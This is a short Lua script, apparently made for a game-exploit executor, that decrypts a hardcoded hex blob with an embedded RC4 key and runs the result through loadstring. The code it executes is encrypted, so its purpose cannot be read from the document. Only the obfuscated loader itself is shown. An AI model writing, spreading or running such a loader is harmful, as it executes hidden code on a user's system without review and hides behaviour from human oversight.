--[[ ⚓ El Capitan on top ]]
local k="f6ceaed8dbfffa82273caef12aa0fd3604a70fd4b063fb8d21b18bb14a10534e"
local d="a18f65c8afdd0b232df993a78245553cadacd98d2fb99672c63e4fabcf42cfcc793d7c77711d6b2f865136994b347c33349f9a237525b03b933bc3b2efff8cd08980b057ffa9d6184c59d8025908dc52be12389353e0d2838941d8d6db85134e906c0b5dbc15a39eccc51ac21457fdb29ec54c1d094b6d0297aefb811950b3b871508130b1ed657a4a67ee2cdc0b62ac8c33ed820b2237baa21b21b7c4f6e1eb5fb95a12e89da913de9dfc8c549418e98ccde64827342f41c245b885497ca551ee7fbb4792c55c2dcc6fb985808e7df644535d32e1cb059fe41a628879cb11747d1b6d864e6f7e7fa8a132fd5f2e2a0c898fd538766a4d5238c2b37c2fef86a1896eaa76ed2adbd40b8e0a067164680db38fc6789651a848bbc246a25d68465d568ad52907ca4efa4f4e1c8ac7f581fba2f133d373d250b6a4237d097f60809741d443d6e24c8dcb95f9b4b1268e59bf81df56b5f979f93e8894e004123d7c78ac24a2ef7d0cbebcea3e64d68383809864b25150452a1b852e5dd8a0a93e3729ea785f982ffa949a844700f9e6ec278c4c8b7e13ef5f75310f74788688e8a7e51960a40855b34090dc24bc87eead706e5b8073afc4a1feda312c120f47ca1b0fa9e6b8f0ba4eb99ce31568338aaad6678475daa60f122452a960e6fc401372885b3ce4"
local function hx(s)
  local r={}
  for i=1,#s,2 do r[#r+1]=tonumber(s:sub(i,i+1),16) end
  return r
end
local function rc4(key,data)
  local S={}
  for i=0,255 do S[i]=i end
  local j=0
  for i=0,255 do
    j=(j+S[i]+key[i%#key+1])%256
    S[i],S[j]=S[j],S[i]
  end
  local out={}
  local i,j=0,0
  for n=1,#data do
    i=(i+1)%256
    j=(j+S[i])%256
    S[i],S[j]=S[j],S[i]
    local t=(S[i]+S[j])%256
    out[n]=string.char(bit32.bxor(data[n],S[t]))
  end
  return table.concat(out)
end
local kb=hx(k)
local db=hx(d)
local src=rc4(kb,db)
local fn,err=loadstring(src)
if not fn then error(err) end
fn()
